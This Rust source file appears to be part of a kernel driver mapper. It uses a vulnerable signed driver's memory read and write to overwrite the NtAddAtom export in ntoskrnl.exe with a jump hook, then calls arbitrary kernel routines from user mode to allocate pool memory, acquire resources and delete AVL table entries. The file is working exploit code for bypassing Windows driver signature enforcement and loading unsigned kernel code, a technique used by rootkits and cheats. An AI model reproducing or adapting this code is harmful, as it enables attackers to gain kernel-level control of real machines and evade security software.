use std::mem;
use peload_rs::memory::MemoryProtect;
use windows_sys::Win32::Foundation::TRUE;
use winkernl_rs::sys::{BOOLEAN, PERESOURCE, POOL_TYPE, PRTL_AVL_TABLE, PVOID};
use x86_64::VirtAddr;
use crate::DriverMap;
use crate::mapper::{AllocMode, AllocType, FuncHook, VulnDriverMap};
use crate::mapper::err::MapErr;


pub const FUNC_HOOK_NAME: &str = "NtAddAtom";
const MODULE_HOOK: &str = "ntoskrnl.exe";
const MODULE_HOOK_PATH: &str = r"C:\Windows\System32\ntoskrnl.exe";
pub const DLL_HOOK: &str = "ntdll.dll";

pub enum ExecuteMode<'a, T: DriverMap> {
    Default(Option<FuncHook>),
    Custom(&'a dyn Fn(&mut T, VirtAddr, u64, u64, u64, u64) -> Result<u64, T::E>),
}

impl<'a, T: DriverMap> Default for ExecuteMode<'a, T> {
    fn default() -> Self {
        ExecuteMode::Default(None)
    }
}



pub struct RsrcAcquired<'a, 'b, T: DriverMap> {
    pub mapper: &'a mut VulnDriverMap<'b, T>,
    pub rsrc: PERESOURCE
}

impl<'a, 'b, T: DriverMap> RsrcAcquired<'a, 'b, T> {
    pub fn new(mapper: &'a mut VulnDriverMap<'b, T>, rsrc: PERESOURCE) -> Result<Self, MapErr<T::E>> {
        mapper.acquire_ressource_exclusive_lite(rsrc, TRUE as _)?;
        Ok(Self { mapper, rsrc })
    }
}


impl<'a, 'b, T: DriverMap> Drop for RsrcAcquired<'a, 'b, T> {
    fn drop(&mut self) {
        match self.mapper.ex_release_ressource_lite(self.rsrc) {
            Ok(_) => (),
            Err(_) => panic!("Failed to release ressource")
        }
    }
}

pub struct PoolGuard<'a, 'b, T: DriverMap> {
    base: VirtAddr,
    vuln_driver: &'a mut VulnDriverMap<'b, T>,
}

impl <'a, 'b, T: DriverMap> PoolGuard<'a, 'b, T> {
    pub fn new(vuln: &'a mut VulnDriverMap<'b, T>, protect: POOL_TYPE, size: usize) -> Result<PoolGuard<'a, 'b, T>, MapErr<T::E>>  {
        let base = VirtAddr::new(vuln.alloc_pool(protect, size)?);
        Ok(PoolGuard { base, vuln_driver: vuln })
    }
}

impl <'a, 'b, T: DriverMap> Drop for PoolGuard<'a, 'b, T> {
    fn drop(&mut self) {
        match self.vuln_driver.free_pool(self.base.as_u64()) {
            Ok(_) => (),
            Err(_) => panic!("Failed to free allocation ({:#x})", self.base.as_u64())
        }
    }
}

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn change_hook_on(&mut self, target: VirtAddr) -> Result<(), MapErr<T::E>> {
        let victim_func;
        let original_bytes;
        if let ExecuteMode::Default(func) = &mut self.option.execute_mode {
            if let Some(hook) = func.take() {
                if hook.target_func == target {
                    *func = Some(hook);
                    return Ok(());
                }
                victim_func = hook.victim_func;
                original_bytes = hook.original_bytes;
            } else {
                let exported = self.get_func_addr(MODULE_HOOK, MODULE_HOOK_PATH, FUNC_HOOK_NAME)?;
                let mut orig = vec![0u8; 14];
                self.vuln_read_memory(exported, &mut orig)?;
                victim_func = exported;
                original_bytes = orig;
            }
        } else {
            return Ok(())
        }

        let next_insn = victim_func.as_u64() + 5;
        let rel = (target.as_u64() as i64) - (next_insn as i64);
        if let Ok(rel_32) = i32::try_from(rel) {
            let rel_bytes = rel_32.to_le_bytes();
            let mut new_bytes = [0u8; 5];
            new_bytes[0] = 0xE9;
            new_bytes[1..5].copy_from_slice(&rel_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        } else {
            let mut new_bytes = [0u8; 14];
            new_bytes[0] = 0xFF;
            new_bytes[1] = 0x25;
            new_bytes[2] = 0x00;
            new_bytes[3] = 0x00;
            new_bytes[4] = 0x00;
            new_bytes[5] = 0x00;
            let target_bytes = target.as_u64().to_le_bytes();
            new_bytes[6..14].copy_from_slice(&target_bytes);
            self.vuln_write_memory(victim_func, &new_bytes)?;
        }
        self.option.execute_mode = ExecuteMode::Default(Some(FuncHook { victim_func, original_bytes, target_func: target }));
        Ok(())
    }

    pub fn call_function(&mut self, target: VirtAddr, rcx: u64, rdx: u64, r8: u64, r9: u64) -> Result<u64, MapErr<T::E>> {
        match self.option.execute_mode {
            ExecuteMode::Default(_) => {
                self.change_hook_on(target)?;
                unsafe {
                    let ntopen: extern "system" fn(u64, u64, u64, u64) -> u64 = mem::transmute(self.func_hooked);
                    Ok(ntopen(rcx, rdx, r8, r9))
                }
            }
            ExecuteMode::Custom(func) => func(&mut self.mapper, self.ex_acquire_resource_exclusive_lite, rcx, rdx, r8, r9).map_err(MapErr::Execute),
        }
    }

    pub fn acquire_ressource_exclusive_lite(&mut self, rsrc: PERESOURCE, b: BOOLEAN) -> Result<(), MapErr<T::E>> {
        let result = self.call_function(self.ex_acquire_resource_exclusive_lite, rsrc as u64, b as u64, 0, 0)? as BOOLEAN;
        if result == 0 {
            return Err(MapErr::ExAcquireError)
        }
        Ok(())
    }

    pub fn ex_release_ressource_lite(&mut self, rsrc: PERESOURCE) -> Result<(), MapErr<T::E>> {
        self.call_function(self.ex_release_resource_lite, rsrc as u64, 0, 0, 0)?;
        Ok(())
    }

    pub fn alloc_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        let base = self.call_function(self.alloc_pool, pool_type as u64, num_bytes as u64, 0, 0)?;
        if base == 0 {
            return Err(MapErr::AllocationFailed);
        }
        Ok(base)
    }
    
    pub fn free_pool(&mut self, base: u64) -> Result<(), MapErr<T::E>> {
        self.call_function(self.free_pool, base, 0, 0, 0)?;
        Ok(())
    }

    pub fn alloc_contiguous_memory(&mut self, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        let res = self.call_function(self.alloc_contiguous_node, num_bytes as u64, u64::MAX, 0, 0)?;
        Ok(res)
    }

    pub(crate) unsafe fn raw_free_memory(&mut self, addr: u64) -> Result<(), MapErr<T::E>> {
        self.call_function(self.free_func, addr, 0, 0, 0)?;
        Ok(())
    }


    pub fn call_rtl_lookup_elm<V>(&mut self, table: PRTL_AVL_TABLE, buf: &mut V) -> Result<*const V, MapErr<T::E>> {
        let res = self.call_function(self.rtl_lookup_elm_table_avl, table as u64, buf as *mut V as u64, 0, 0)?;
        Ok(res as *const V)
    }

    pub fn call_rtl_delete_elm(&mut self, table: PRTL_AVL_TABLE, entry: PVOID) -> Result<bool, MapErr<T::E>> {
        let res = self.call_function(self.rtl_delete_elm_avl, table as u64, entry as u64, 0, 0)? as BOOLEAN;
        Ok(res != 0)
    }

    pub fn mem_protect_to_poool_type(protect: MemoryProtect) -> POOL_TYPE {
        if protect.is_execute() {
            POOL_TYPE::NonPagedPoolExecute
        } else {
            POOL_TYPE::NonPagedPoolNx
        }
    }
    pub fn alloc_memory(&mut self, size: usize, protect: MemoryProtect) -> Result<u64, MapErr<T::E>> {
        match self.option.alloc_mode {
            AllocMode::Default(allc_type) => match allc_type {
                AllocType::Pool => self.alloc_pool(Self::mem_protect_to_poool_type(protect), size),
                AllocType::Contiguous => self.alloc_contiguous_memory(size),
            }
            AllocMode::Custom(ref custom) => (custom.alloc)(&mut self.mapper, protect).map_err(MapErr::CustomAllocFailed)
        }
    }

    pub fn free_memory(&mut self, addr: u64) -> Result<(), MapErr<T::E>> {
        unsafe {
            match self.option.alloc_mode {
                AllocMode::Default(_) => self.raw_free_memory(addr),
                AllocMode::Custom(ref c) => (c.free)(&mut self.mapper, addr).map_err(MapErr::CustomFreeFailed)
            }
        }
    }
}